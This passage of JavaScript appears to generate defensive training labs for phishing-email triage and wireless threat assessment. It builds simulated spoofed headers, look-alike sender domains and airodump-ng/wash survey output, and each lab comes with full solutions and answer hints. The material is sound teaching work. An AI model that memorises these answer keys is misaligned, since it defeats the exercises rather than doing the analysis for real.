      'Authentication-Results: mx1.' + v.real + '; spf=' + v.spf + ' smtp.mailfrom=' + (v.spoof ? 'mailer-' + i + '.ru' : fromDomain) + '; dkim=' + v.dkim + '; dmarc=' + (v.spoof ? 'fail (p=' + v.dmarc.toUpperCase() + ')' : v.vendor ? 'pass' : 'none') + ' header.from=' + (v.spoof ? v.real : fromDomain),
      'From: "' + v.display + '" <' + fromAddr + '>',
      'Reply-To: <' + replyTo + '>',
      'To: <finance.team@' + v.real + '>',
      'Subject: ' + v.subj,
      'Date: Tue, 1 Dec 2026 09:4' + i + ':05 +0000',
      'Message-ID: <' + (90000 + i * 37) + '.' + i + '@' + (v.spoof ? 'mailer-' + i + '.ru' : fromDomain) + '>',
      'X-Mailer: ' + ['PHPMailer 6.8.1', 'Microsoft Outlook 16.0', 'Mutt/2.2'][i % 3],
      'Content-Type: multipart/mixed; boundary="b1_' + i + '"',
      '',
      '--b1_' + i,
      'Content-Type: text/plain',
      '',
      v.link ? 'Please review and confirm here: ' + v.link : v.attach ? 'See attached file ' + v.attach + ' for the documents.' : 'I need this handled discreetly today. Reply only to me.',
      v.attach ? '--b1_' + i + '\nContent-Type: text/html; name="' + v.attach + '"\nContent-Disposition: attachment' : '',
    ].join('\n');
    const files = { 'suspicious.eml': headers };
    const dmarcTxt = '"v=DMARC1; p=' + v.dmarc + '; rua=mailto:dmarc@' + v.real + '"';
    const answerDomain = v.spoof ? v.real : v.vendor ? v.vendor : v.fake;
    const objectives = [
      { id: 'o1', text: 'Inspect the authentication results (SPF/DKIM/DMARC) in suspicious.eml.', check: { cmd: /^(grep|egrep|cat|findstr)\b.*(suspicious\.eml|\|)/i } },
      { id: 'o2', text: 'Submit the IP address of the external server that handed the message to your MX.', check: { submit: K.exact(v.ip) } },
      { id: 'o3', text: v.spoof ? 'The From domain is your own. Submit the domain that actually appears in smtp.mailfrom.' : v.vendor ? 'The message passed SPF/DKIM. Submit the legitimate-looking sender domain it came from.' : 'Submit the look-alike domain used in the From address.', check: { submit: K.exact(v.spoof ? 'mailer-' + i + '.ru' : answerDomain) } },
      { id: 'o4', text: 'Look up your organisation\'s DMARC record with dig.', check: { cmd: new RegExp('^(dig|nslookup)\\b.*_dmarc\\.' + K.esc(v.real)) } },
      { id: 'o5', text: 'Submit the DMARC policy (p=) currently published for ' + v.real + '.', check: { submit: K.exact(v.dmarc, ['p=' + v.dmarc]) } },
    ];
    const solution = ['grep -i "Authentication-Results" suspicious.eml', 'grep "Received: from" suspicious.eml', 'submit ' + v.ip, 'submit ' + (v.spoof ? 'mailer-' + i + '.ru' : answerDomain), 'dig +short TXT _dmarc.' + v.real, 'submit ' + v.dmarc];
    if (i >= 3) {
      objectives.push({ id: 'o6', text: 'Submit the Reply-To address the attacker wants responses sent to.', check: { submit: K.exact(replyTo) } });
      solution.push('submit ' + replyTo);
    }
    const goods = {
      none: 'Move DMARC from p=none to quarantine/reject after monitoring reports, and block/report the sender + purge the message tenant-wide',
      quarantine: 'Purge the message from all mailboxes, block the sender domain/IP and URLs, reset any credentials entered, and run targeted awareness',
      reject: 'Purge the message, block indicators, and verify out-of-band with the vendor/user through a known-good contact; DMARC reject is already in place',
    };
    const rem = K.choice('r1', 'Best response for this ' + v.lure + '?', goods[v.dmarc], ['Reply to the sender asking if the email is legitimate', 'Forward the email to all staff as an example so they recognise it', 'Whitelist the sending IP to avoid false positives'], 'SPF validates the sending IP for the envelope domain, DKIM signs content, and DMARC aligns them with the visible From and tells receivers what to do (none/quarantine/reject). Response: purge, block IOCs, reset exposed credentials, verify via a known-good channel, and train.' + (v.note ? ' ' + v.note : ''), (i + 3) % 4);
    objectives.push({ id: 'o9', text: 'Choose the response in the Remediation panel.', check: { choice: 'r1' } });
    solution.push('rem:r1:' + rem.correct);
    K.add({
      title: 'Phishing Triage: ' + v.lure.replace(/^\w/, (c) => c.toUpperCase()) + ' at ' + v.org,
      domain: 2, difficulty: K.diff(i), estMinutes: 10 + (i % 3) * 3,
      tags: ['email headers', 'SPF', 'DKIM', 'DMARC', 'social engineering'],
      scenario: v.org + ': an employee reported an email titled "' + v.subj + '" via the Report Phish button. The raw message is staged as suspicious.eml. Determine where it really came from, how it evaded or passed authentication, and how to respond.',
      topology: '  ' + v.ip + ' ──SMTP──> mx1.' + v.real + ' (gateway) ──> exch01 ──> user mailbox\n  DNS: ' + v.real + ' publishes SPF + DMARC',
      prompt: 'analyst@soc-ws:~/phish$',
      files,
      commands: [
        { match: new RegExp('^(dig|nslookup)\\b.*_dmarc\\.' + K.esc(v.real)), output: dmarcTxt },
        { match: new RegExp('^(dig|nslookup)\\b.*TXT\\s+' + K.esc(v.real) + '$'), output: '"v=spf1 include:spf.protection.outlook.com ip4:198.51.100.0/24 -all"' },
        { match: /^whois\s+\S+/, output: 'Domain Name: ' + answerDomain.toUpperCase() + '\nCreation Date: 2026-11-' + (20 + (i % 9)) + 'T03:11:09Z\nRegistrar: NameCheap, Inc.\nRegistrant: REDACTED FOR PRIVACY\n(recently registered domains are a strong phishing indicator)' },
        { match: /^ls(\s+-\S+)*\s*$/, output: K.lsOut(files) },
      ],
      objectives,
      remediation: [rem],
      hints: ['grep -i "Authentication-Results\\|Received: from\\|From:\\|Reply-To" suspicious.eml', 'The bottom-most external "Received: from" line names the true sending IP in [brackets]. Then: dig +short TXT _dmarc.' + v.real, 'Answers: ' + v.ip + ', ' + (v.spoof ? 'mailer-' + i + '.ru' : answerDomain) + ', ' + v.dmarc + (i >= 3 ? ', ' + replyTo : '') + '.'],
      solution,
      debrief: 'Lure type: ' + v.lure + '. Exam tie-ins: phishing/BEC, typosquatting, SPF/DKIM/DMARC, email gateway controls, user reporting and awareness training.',
    });
  });

  /* ----------------------------------------------------------------------
     D. WIRELESS THREATS
     ---------------------------------------------------------------------- */
  function airodump(rows) {
    return ' CH  6 ][ Elapsed: 2 mins ][ 2026-12-02 13:58\n\n BSSID              PWR  Beacons  #Data  CH  MB   ENC  CIPHER  AUTH ESSID\n\n' +
      rows.map((r) => ' ' + r[0] + '  ' + String(r[1]).padStart(3) + '  ' + String(r[2]).padStart(7) + '  ' + String(r[3]).padStart(5) + '  ' + String(r[4]).padStart(2) + '  ' + String(r[5]).padEnd(4) + ' ' + r[6].padEnd(4) + ' ' + r[7].padEnd(7) + ' ' + r[8].padEnd(4) + ' ' + r[9]).join('\n');
  }
  const WIFI = [
    { org: 'Northwind Health', kind: 'evil twin (open)', corp: 'NW-Staff', rows: [['3C:84:6A:11:20:01', -48, 812, 233, 1, 866, 'WPA2', 'CCMP', 'MGT', 'NW-Staff'], ['3C:84:6A:11:20:02', -52, 790, 140, 6, 866, 'WPA2', 'CCMP', 'MGT', 'NW-Staff'], ['DE:AD:00:12:7F:9A', -35, 1550, 61, 11, 54, 'OPN', '', '', 'NW-Staff'], ['3C:84:6A:11:20:09', -60, 700, 12, 11, 866, 'WPA2', 'CCMP', 'PSK', 'NW-Guest']], bad: 'DE:AD:00:12:7F:9A', q: 'Submit the encryption shown for the rogue network.', a: /^(opn|open|none)$/i, aText: 'OPN',
      fix: 'Enforce 802.1X/EAP-TLS with server-certificate validation on clients and deploy WIPS to detect/contain SSID impersonation' },
    { org: 'Contoso Logistics', kind: 'legacy WEP', corp: 'CL-Scanners', rows: [['00:1A:2B:30:00:10', -55, 600, 980, 1, 54, 'WEP', 'WEP', '', 'CL-Scanners'], ['00:1A:2B:30:00:20', -50, 640, 400, 6, 866, 'WPA2', 'CCMP', 'MGT', 'CL-Corp'], ['00:1A:2B:30:00:30', -63, 610, 22, 11, 866, 'WPA2', 'CCMP', 'PSK', 'CL-Guest']], bad: '00:1A:2B:30:00:10', q: 'Submit the encryption protocol the scanner network uses.', a: /^wep$/i, aText: 'WEP',
      fix: 'Replace or upgrade the handheld scanners to WPA2/WPA3-Enterprise and decommission the WEP SSID' },
    { org: 'Fabrikam Bank', kind: 'WPS enabled', corp: 'FB-Branch', rows: [['A0:63:91:44:01:01', -45, 900, 300, 1, 866, 'WPA2', 'CCMP', 'PSK', 'FB-Branch'], ['A0:63:91:44:01:02', -58, 870, 50, 6, 866, 'WPA2', 'CCMP', 'PSK', 'FB-Branch-IoT']], bad: 'A0:63:91:44:01:02', q: 'Submit the WPS version advertised by the vulnerable AP.', a: /^(wps )?2\.0$/i, aText: '2.0', wash: 'BSSID               Ch  dBm  WPS  Lck  Vendor    ESSID\nA0:63:91:44:01:01    1  -45            No   (WPS disabled)  FB-Branch\nA0:63:91:44:01:02    6  -58  2.0  No   Netgear   FB-Branch-IoT',
      fix: 'Disable WPS on all access points (PIN brute force exposes the PSK) and move IoT to a segmented network with unique PSKs/802.1X' },
    { org: 'Tailspin Toys', kind: 'deauthentication flood', corp: 'TT-Store', rows: [['F0:9F:C2:10:10:10', -40, 1200, 15, 6, 866, 'WPA2', 'CCMP', 'PSK', 'TT-Store'], ['F0:9F:C2:10:10:11', -47, 1180, 10, 11, 866, 'WPA2', 'CCMP', 'PSK', 'TT-POS']], bad: '66:12:9C:00:AB:CD', q: 'Submit the 802.11 management frame type being flooded.', a: /^(deauth(entication)?( frames?)?)$/i, aText: 'deauthentication', wids: '13:41:02 ALERT deauth flood src=66:12:9C:00:AB:CD dst=FF:FF:FF:FF:FF:FF bssid=F0:9F:C2:10:10:11 rate=420/s\n13:41:05 ALERT deauth flood src=66:12:9C:00:AB:CD dst=FF:FF:FF:FF:FF:FF bssid=F0:9F:C2:10:10:11 rate=433/s\n13:41:09 INFO POS terminals reconnecting (17 clients)',
      fix: 'Enable 802.11w Protected Management Frames (mandatory in WPA3), and locate the transmitter with WIPS triangulation' },
    { org: 'Adatum Energy', kind: 'rogue AP on the LAN', corp: 'AE-Corp', rows: [['70:3A:CB:20:00:01', -50, 800, 200, 1, 866, 'WPA2', 'CCMP', 'MGT', 'AE-Corp'], ['B8:27:EB:9C:44:12', -42, 900, 610, 11, 144, 'WPA2', 'CCMP', 'PSK', 'DIRECT-printer-hall2'], ['70:3A:CB:20:00:02', -57, 780, 90, 6, 866, 'WPA2', 'CCMP', 'MGT', 'AE-Corp']], bad: 'B8:27:EB:9C:44:12', q: 'Submit the switch port where the rogue AP\'s wired MAC was learned.', a: /^(gi|gigabitethernet)?1\/0\/37$/i, aText: 'Gi1/0/37', mac: 'Vlan  Mac Address       Type     Ports\n----  -----------       ----     -----\n 20   b827.eb9c.4413    DYNAMIC  Gi1/0/37\n 20   703a.cb20.0010    DYNAMIC  Gi1/0/48\n 20   0050.56a1.22c0    DYNAMIC  Gi1/0/12',
      fix: 'Shut the port, enable 802.1X/NAC port authentication, and run continuous rogue-AP detection correlating wireless and wired MACs' },
    { org: 'Litware Labs', kind: 'WPA/TKIP downgrade', corp: 'LW-Lab', rows: [['40:B0:76:01:01:01', -49, 700, 300, 1, 866, 'WPA2', 'CCMP', 'PSK', 'LW-Office'], ['40:B0:76:01:01:05', -55, 690, 120, 6, 54, 'WPA', 'TKIP', 'PSK', 'LW-Lab']], bad: '40:B0:76:01:01:05', q: 'Submit the cipher used by the weak network.', a: /^tkip$/i, aText: 'TKIP',
      fix: 'Disable WPA/TKIP and mixed mode; require WPA2-CCMP (AES) or WPA3-SAE' },
    { org: 'Proseware Insurance', kind: 'evil twin with captive portal', corp: 'Proseware-Guest', rows: [['0C:8D:DB:70:00:01', -52, 760, 450, 1, 866, 'OPN', '', '', 'Proseware-Guest'], ['16:8D:DB:70:00:99', -33, 1500, 310, 1, 866, 'OPN', '', '', 'Proseware-Guest'], ['0C:8D:DB:70:00:02', -58, 720, 600, 6, 866, 'WPA2', 'CCMP', 'MGT', 'Proseware']], bad: '16:8D:DB:70:00:99', q: 'Submit the signal strength (PWR) of the impostor AP.', a: /^-33$/, aText: '-33',
      fix: 'Replace the open guest SSID with OWE/WPA3 or a PSK, train users not to enter corporate creds on portals, and use WIPS to contain the twin' },
    { org: 'Woodgrove Retail', kind: 'default-configured consumer AP', corp: 'WG-Corp', rows: [['10:7B:44:00:00:01', -46, 800, 120, 1, 866, 'WPA2', 'CCMP', 'MGT', 'WG-Corp'], ['C0:56:27:11:22:33', -50, 820, 75, 6, 300, 'WPA2', 'CCMP', 'PSK', 'linksys']], bad: 'C0:56:27:11:22:33', q: 'Submit the default SSID it broadcasts.', a: /^linksys$/i, aText: 'linksys',
      fix: 'Remove the unauthorised device, enforce a wireless policy, and detect unapproved SSIDs/vendors with WIPS' },
    { org: 'Wide World Importers', kind: 'KARMA / probe-response attack', corp: 'WWI-Corp', rows: [['54:EC:2F:00:00:01', -50, 900, 240, 1, 866, 'WPA2', 'CCMP', 'MGT', 'WWI-Corp'], ['02:13:37:BE:EF:01', -38, 3100, 88, 11, 54, 'OPN', '', '', 'HomeWiFi'], ['02:13:37:BE:EF:01', -38, 3100, 88, 11, 54, 'OPN', '', '', 'Starbucks'], ['02:13:37:BE:EF:01', -38, 3100, 88, 11, 54, 'OPN', '', '', 'Airport_Free_WiFi']], bad: '02:13:37:BE:EF:01', q: 'Submit how many different ESSIDs that single BSSID answers to.', a: /^3$/, aText: '3',
      fix: 'Disable auto-join for open networks on managed laptops via MDM, prune saved-network lists, and require VPN on untrusted Wi-Fi' },
    { org: 'Trey Research', kind: 'PMKID / weak PSK exposure', corp: 'TR-Lab', rows: [['E4:5F:01:00:00:07', -44, 880, 300, 6, 866, 'WPA2', 'CCMP', 'PSK', 'TR-Lab'], ['E4:5F:01:00:00:08', -48, 860, 210, 11, 866, 'WPA3', 'CCMP', 'SAE', 'TR-Secure']], bad: 'E4:5F:01:00:00:07', q: 'Submit the AUTH method of the network vulnerable to offline PSK cracking.', a: /^psk$/i, aText: 'PSK',
      fix: 'Move the lab network to WPA3-SAE or WPA2-Enterprise and replace the shared passphrase with per-user credentials' },
  ];
  WIFI.forEach((v, i) => {
    const files = { 'site-survey.txt': 'Authorized wireless assessment - ' + v.org + '\nApproved corporate SSIDs: ' + [...new Set(v.rows.filter((r) => r[0].startsWith(v.rows[0][0].slice(0, 8))).map((r) => r[9]))].join(', ') + '\nApproved AP vendor OUI: ' + v.rows[0][0].slice(0, 8) };
    if (v.wids) files['wids.log'] = v.wids;
    const commands = [
      { match: /^airodump-ng\b.*wlan0mon/, output: airodump(v.rows) },
      { match: /^airmon-ng\s+start\s+wlan0$/, output: 'PHY     Interface       Driver          Chipset\nphy0    wlan0           ath9k_htc       Qualcomm Atheros AR9271\n                (monitor mode enabled on wlan0mon)' },
      { match: /^ls(\s+-\S+)*\s*$/, output: K.lsOut(files) },
    ];
    if (v.wash) commands.unshift({ match: /^wash\b.*wlan0mon/, output: v.wash });
    if (v.mac) commands.unshift({ match: /^show\s+mac\s+address-table\b/i, output: v.mac });
    const objectives = [
      { id: 'o1', text: 'Put the adapter in monitor mode and capture beacons with airodump-ng on wlan0mon.', check: { cmd: /^airodump-ng\b.*wlan0mon/ } },
      { id: 'o2', text: v.kind === 'deauthentication flood' ? 'Read wids.log and submit the MAC address of the attacking transmitter.' : 'Submit the BSSID of the rogue / weak access point.', check: { submit: K.exact(v.bad) } },
      { id: 'o3', text: v.q, check: { submit: v.a } },
    ];
    const solution = ['airmon-ng start wlan0', 'airodump-ng wlan0mon'];
    if (v.wids) solution.push('cat wids.log');
    solution.push('submit ' + v.bad);
    if (v.wash) { objectives.push({ id: 'o4', text: 'Scan for WPS-enabled APs with wash.', check: { cmd: /^wash\b.*wlan0mon/ } }); solution.push('wash -i wlan0mon'); }
    if (v.mac) { objectives.push({ id: 'o4', text: 'On the access switch, look up the MAC address table (show mac address-table).', check: { cmd: /^show\s+mac\s+address-table\b/i } }); solution.push('show mac address-table'); }
    solution.push('submit ' + v.aText);
    const rem = K.choice('r1', 'Best mitigation for the ' + v.kind + '?', v.fix, ['Hide the corporate SSID (disable broadcast)', 'Enable MAC address filtering on all APs', 'Increase AP transmit power to drown out the attacker'], 'Hidden SSIDs and MAC filtering are trivially bypassed (SSIDs leak in probe requests, MACs can be spoofed). Strong authentication (WPA3/802.1X with certificate validation), PMF and WIPS address wireless threats.', (i + 2) % 4);
    objectives.push({ id: 'o9', text: 'Choose the mitigation in the Remediation panel.', check: { choice: 'r1' } });
    solution.push('rem:r1:' + rem.correct);
    K.add({
      title: 'Wireless Assessment: ' + v.kind.replace(/^\w/, (c) => c.toUpperCase()) + ' at ' + v.org,
      domain: 2, difficulty: K.diff(i), estMinutes: 10 + (i % 3) * 3,
      tags: ['airodump-ng', 'wireless', 'rogue AP', v.kind],
      scenario: v.org + ' authorized a wireless walk-through after users reported odd connection prompts around the "' + v.corp + '" network. Using a monitor-mode adapter, survey the airspace, identify the rogue or weak access point, and recommend the correct mitigation.',
      topology: '  [ analyst laptop + Alfa adapter (wlan0) ] ~~~ 2.4/5 GHz ~~~ APs on site\n  Approved vendor OUI: ' + v.rows[0][0].slice(0, 8) + '   Corporate SSID: ' + v.corp,
      prompt: 'analyst@wifi-kit:~$',
      files,
      commands,
      objectives,
      remediation: [rem],
      hints: ['airmon-ng start wlan0  then  airodump-ng wlan0mon', 'Compare BSSIDs/OUIs, encryption (ENC/CIPHER/AUTH) and ESSIDs against site-survey.txt.', 'Answers: ' + v.bad + ' and ' + v.aText + '.'],
      solution,
      debrief: 'Threat: ' + v.kind + '. Exam tie-ins: rogue APs, evil twins, WEP/WPA/TKIP weaknesses, WPS, deauthentication, WPA3/SAE, 802.1X, PMF and WIPS.',
    });
  });
})();
